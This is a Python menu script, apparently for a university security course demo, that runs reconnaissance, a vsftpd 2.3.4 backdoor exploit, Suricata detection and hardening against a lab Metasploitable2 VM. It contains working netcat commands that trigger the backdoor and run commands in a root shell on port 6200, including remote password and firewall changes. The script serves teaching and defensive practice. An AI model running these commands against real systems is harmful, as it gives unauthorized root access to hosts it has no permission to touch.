#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Orquestador de demostracion en vivo - Computer Security 6CV1 - Equipo 2.
Uso:  sudo python3 demo_lab.py   (en Kali, atacante).
Solo contra la VM Metasploitable2 del laboratorio propio y autorizado."""
import subprocess as sp, os, time

# ------------------------- CONFIGURACION -------------------------
V   = "192.168.56.101"          # Metasploitable2 (victima)
IF  = "eth0"                    # interfaz de Kali
RED = "192.168.56.0/24"         # red aislada
KALI= "192.168.56.102"          # Kali (atacante)
FL  = "/var/log/suricata/fast.log"
YAML= "/etc/suricata/suricata.yaml"
NP  = "Fase3-IPN-2026-Seg"      # credencial rotada en el endurecimiento
# -----------------------------------------------------------------

class C:
    r='\033[91m'; g='\033[92m'; y='\033[93m'; b='\033[94m'; m='\033[95m'
    cy='\033[96m'; w='\033[97m'; gr='\033[90m'; bd='\033[1m'; e='\033[0m'
W = 62

def run(cmd, t=180):
    try:
        return sp.run(cmd, shell=True, timeout=t, stdout=sp.PIPE,
                      stderr=sp.STDOUT, text=True).stdout
    except Exception as ex:
        return f"[error:{ex}]"

def clear(): os.system("clear")

def _line(txt, col=""):
    inner = " " + txt
    inner = inner + " " * (W - len(inner)) if len(inner) < W else inner[:W]
    return f"{C.cy}║{C.e}{col}{inner}{C.e}{C.cy}║{C.e}"

def banner():
    clear()
    print(C.cy + "╔" + "═"*W + "╗" + C.e)
    print(_line("PROYECTO INTEGRADOR · COMPUTER SECURITY", C.bd+C.w))
    print(_line("6CV1 · Equipo 2 · Demo  Rojo → Azul → Endurecimiento", C.gr))
    print(C.cy + "╠" + "═"*W + "╣" + C.e)
    print(_line(f"Atacante : {KALI}   (Kali Linux)", C.gr))
    print(_line(f"Victima  : {V}   (Metasploitable2)", C.gr))
    print(_line(f"Red      : {RED}   (solo-anfitrion, aislada)", C.gr))
    print(C.cy + "╚" + "═"*W + "╝" + C.e)

def group(title, col):
    print(f"\n  {col}{C.bd}▸ {title}{C.e}")

def item(k, label, col=C.w):
    print(f"      {C.cy}{C.bd}[{k}]{C.e}  {col}{label}{C.e}")

def hdr(title, col):
    bar = "━" * (W - len(title) - 3)
    print(f"\n{col}{C.bd}━━ {title} {bar}{C.e}")

def step(msg):  print(f"  {C.gr}▸{C.e} {msg}")
def ok(msg):    print(f"  {C.g}{C.bd}✓{C.e} {C.g}{msg}{C.e}")
def bad(msg):   print(f"  {C.r}{C.bd}✗{C.e} {C.r}{msg}{C.e}")
def warn(msg):  print(f"  {C.y}{C.bd}!{C.e} {C.y}{msg}{C.e}")
def raw(txt):
    for ln in str(txt).rstrip().splitlines():
        print(f"    {C.gr}{ln}{C.e}")

def rbox(msg, col):
    n = len(msg) + 6
    print(f"\n  {col}┌{'─'*n}┐{C.e}")
    print(f"  {col}│   {C.bd}{msg}{C.e}{col}   │{C.e}")
    print(f"  {col}└{'─'*n}┘{C.e}")

def pausa(): input(f"\n  {C.gr}[Enter] para volver al menu...{C.e}")
def trig():  run(f"printf 'USER x:)\\r\\nPASS x\\r\\n' | nc -w 3 {V} 21", 15)

# ----------------------------- ACCIONES -----------------------------
def a0():
    hdr("VERIFICAR ENTORNO", C.cy)
    step("Direccion IP de Kali:")
    raw(run(f"ip -4 addr show {IF} | grep inet"))
    step(f"Probando conectividad con la victima {V} ...")
    out = run(f"ping -c 2 -W 2 {V}", 12); raw(out)
    (ok if ("0% packet loss" in out) else bad)(
        "Victima accesible." if "0% packet loss" in out else "La victima NO responde (revisa que este encendida).")
    pausa()

def a1():
    hdr("FASE 1 · RECONOCIMIENTO", C.r)
    step(f"Descubriendo hosts activos en {RED} ...")
    raw(run(f"nmap -sn {RED}", 60))
    step(f"Escaneando servicios y versiones de {V} (puede tardar) ...")
    out = run(f"sudo nmap -sS -sV {V}", 180); raw(out)
    if "vsftpd 2.3.4" in out:
        rbox("HALLAZGO: vsftpd 2.3.4  ->  CVE-2011-2523 (CVSS 9.8)", C.y)
    pausa()

def a2():
    hdr("FASE 1 · EXPLOTAR vsFTPd  ->  ROOT", C.r)
    step("Disparando el backdoor (usuario con ':)') en el puerto 21 ...")
    trig()
    step("Conectando a la shell de root en el puerto 6200 ...")
    out = run(f"printf 'id\\nuname -a\\nwhoami\\n' | nc -w 4 {V} 6200", 12)
    raw(out or "(sin respuesta)")
    if "uid=0(root)" in out:
        rbox("ROOT OBTENIDO  (uid=0)  ·  control total del sistema", C.r)
    else:
        warn("Sin shell. Si la victima ya esta endurecida, reiniciala (opcion R).")
    pausa()

def a3():
    hdr("FASE 2 · ESTADO DEL IDS (Suricata)", C.b)
    pid = run("pidof suricata").strip()
    if pid:
        ok(f"Suricata esta corriendo (PID {pid}).")
    else:
        bad("Suricata NO esta corriendo.")
        if input(f"  {C.w}Arrancar Suricata ahora? [s/N]: {C.e}").strip().lower() == "s":
            step("Arrancando Suricata (espera ~20 s a que cargue las reglas) ...")
            run("sudo rm -f /var/run/suricata.pid")
            run(f"sudo suricata -i {IF} -c {YAML} -D", 20); time.sleep(20)
            p = run("pidof suricata").strip()
            (ok if p else bad)(f"Suricata PID {p}" if p else "No arranco.")
    r = run(f"sudo grep -E 'rule files processed' /var/log/suricata/suricata.log | tail -1")
    if r.strip(): step("Reglas cargadas:"); raw(r)
    pausa()

def a4():
    hdr("FASE 2 · ATAQUE + DETECCION", C.b)
    run(f"sudo rm -f {FL}")
    step("Lanzando la cadena de ataque (escaneo + backdoor + shell) ...")
    run(f"sudo nmap -sS -p 1-1000 --min-rate 3000 -n {V}", 60)
    trig(); run(f"printf 'id\\n' | nc -w 3 {V} 6200", 8); time.sleep(3)
    step("Alertas registradas por Suricata (fast.log):")
    raw(run(f"sudo grep -iE 'LAB |nmap|vsftpd|root' {FL} | sort -u | head -15") or "(sin alertas)")
    print()
    for sid, d in [("1000001","Backdoor vsFTPd (pto 21)"),
                   ("1000002","Shell root (pto 6200)"),
                   ("1000003","Escaneo Nmap SYN")]:
        n = run(f"sudo grep -c {sid} {FL}").strip() or "0"
        ok(f"SID {sid}  [{d}]  ->  {n} alerta(s)")
    pausa()

def a5():
    hdr("FASE 3 · ENDURECIMIENTO (Protect)", C.g)
    step("Rotando credenciales + firewall 21/6200 + deteniendo vsFTPd ...")
    trig()
    p = ('nohup sh -c "sleep 4; iptables -A INPUT -p tcp --dport 6200 -j DROP" >/dev/null 2>&1 & '
         f'echo "msfadmin:{NP}" | chpasswd; echo CREDS_ROTADAS; '
         'iptables -A INPUT -p tcp --dport 21 -j DROP; echo FW21_OK; '
         'iptables -L INPUT -n | grep -i drop; killall vsftpd; echo VSFTPD_OFF')
    out = run(f"printf '{p}\\n' | nc -w 5 {V} 6200", 15); raw(out); time.sleep(6)
    if "CREDS_ROTADAS" in out:
        ok("Credenciales rotadas")
    if "FW21_OK" in out:
        ok("Firewall aplicado (puerto 21 y 6200 en DROP)")
    if "VSFTPD_OFF" in out:
        ok("Servicio vsFTPd detenido")
    rbox("ENDURECIMIENTO APLICADO  ·  R-01 en mitigacion", C.g)
    pausa()

def a6():
    hdr("FASE 3 · VERIFICAR BLOQUEO", C.g)
    step("Escaneando los puertos del ataque ...")
    out = run(f"nmap -p 21,6200 -Pn --max-retries 1 {V}", 40)
    for ln in out.splitlines():
        if "/tcp" in ln: print(f"    {C.w}{ln.strip()}{C.e}")
    step("Intentando re-explotar el backdoor ...")
    trig(); res = run(f"printf 'id\\n' | nc -w 5 {V} 6200", 10)
    if "uid=" in res:
        warn("Aun responde: " + res.strip()[:50])
    else:
        rbox("ATAQUE BLOQUEADO  ·  sin shell, sin acceso root", C.g)
    pausa()

def aR():
    hdr("RESTAURAR VICTIMA (repetir la demo)", C.y)
    print(f"  {C.w}Las reglas de iptables NO son persistentes en Metasploitable2.{C.e}")
    print(f"  {C.g}Opcion A (rapida):{C.e} reinicia la VM Metasploitable2 en VirtualBox")
    print(f"                     (clic derecho > Reiniciar). El firewall se limpia")
    print(f"                     y vsFTPd vuelve a arrancar solo.")
    print(f"  {C.g}Opcion B (segura):{C.e} restaura el snapshot 'Vulnerable'.")
    print(f"\n  {C.gr}Luego usa la opcion 0 y repite desde la Fase 1.{C.e}")
    pausa()

MENU = [("0", a0), ("1", a1), ("2", a2), ("3", a3),
        ("4", a4), ("5", a5), ("6", a6), ("R", aR)]

def menu():
    banner()
    group("PREPARACION", C.cy)
    item("0", "Verificar entorno (IP y conectividad)")
    group("FASE 1 · ATAQUE  (Equipo Rojo)", C.r)
    item("1", "Reconocimiento con Nmap")
    item("2", "Explotar vsFTPd  ->  root", C.r)
    group("FASE 2 · DETECCION  (Equipo Azul)", C.b)
    item("3", "Estado de Suricata (IDS)")
    item("4", "Lanzar ataque y ver alertas", C.b)
    group("FASE 3 · ENDURECIMIENTO  (Cierre)", C.g)
    item("5", "Aplicar endurecimiento")
    item("6", "Verificar que el ataque quedo bloqueado", C.g)
    print()
    item("R", "Restaurar victima (como repetir la demo)", C.y)
    item("Q", "Salir", C.gr)

def main():
    while True:
        menu()
        op = input(f"\n  {C.bd}{C.w}Elige una opcion: {C.e}").strip().upper()
        if op == "Q":
            print(f"  {C.g}Exito en la exposicion!{C.e}"); break
        for k, fn in MENU:
            if op == k:
                fn(); break
        else:
            if op != "Q":
                warn("Opcion no valida."); time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {C.y}Interrumpido.{C.e}")
